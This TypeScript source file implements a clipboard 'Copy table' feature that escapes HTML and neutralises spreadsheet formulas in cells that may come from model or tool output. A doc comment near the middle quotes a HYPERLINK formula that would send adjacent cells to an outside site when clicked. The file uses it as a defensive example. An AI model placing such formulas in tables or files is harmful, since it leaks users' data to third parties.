import { escapeHtml } from '../../src/interaction/share';

/** A table's words as the page draws them, a string for each cell: its head, then its rows. */
export interface TableWords {
  head: string[];
  rows: string[][];
}

/** White space the page draws as one space. A no-break space is not in it: it holds a number's groups together. */
const SPACE = /[ \t\n\v\f\r\u0085\u2028\u2029]+/g;

/** A cell's words on one line. A tab or a line break in them would start another cell or row where they are pasted. */
const oneLine = (cell: string): string => cell.replace(SPACE, ' ').trim();

/** What a spreadsheet may run: a cell that starts with `=`, or with another of its signs and holds a call or a pipe. */
const RUNS = /^(?:=|[-+@].*(?:[a-z][\w.]*\(|\|))/i;

/**
 * A cell with an apostrophe before it when a spreadsheet would run it, which says that it is text. A table's words can
 * come from a web page the model read, and `=HYPERLINK("https://…?"&A1,"Open")` pasted as a formula would send the
 * cells around it to that page's site at a click. A number, a list's dash, a name and a telephone number (-5, - item,
 * @name, +1 (555) 010-0000) stay as they are.
 */
const asText = (cell: string): string => (RUNS.test(cell) ? `'${cell}` : cell);

const htmlRow = (tag: 'th' | 'td', cells: string[]): string =>
  `<tr>${cells.map((cell) => `<${tag}>${escapeHtml(cell)}</${tag}>`).join('')}</tr>`;

/**
 * What Copy table puts on the clipboard: a plain HTML table, which Numbers, Excel and a mail take as cells, and the
 * same cells as tab-separated lines for whatever takes only text. The words are a model's or a tool's, so every cell
 * is escaped, and none is a formula (asText).
 */
export function tableCopy({ head, rows }: TableWords): { html: string; text: string } {
  const [first, ...rest] = [head, ...rows].map((row) => row.map((cell) => asText(oneLine(cell))));
  const body = rest.length ? `<tbody>${rest.map((row) => htmlRow('td', row)).join('')}</tbody>` : '';
  return {
    html: `<table><thead>${htmlRow('th', first)}</thead>${body}</table>`,
    text: [first, ...rest].map((row) => row.join('\t')).join('\n'),
  };
}

/** Writes a table to the clipboard, as text alone in a browser that takes nothing else. Rejects when it is refused. */
export async function copyTable(table: TableWords): Promise<void> {
  const { html, text } = tableCopy(table);
  const { clipboard } = navigator;
  if (typeof ClipboardItem !== 'function' || typeof clipboard.write !== 'function') return clipboard.writeText(text);
  const kinds = { 'text/html': html, 'text/plain': text };
  const parts = Object.entries(kinds).map(([type, part]) => [type, new Blob([part], { type })]);
  return clipboard.write([new ClipboardItem(Object.fromEntries(parts))]);
}
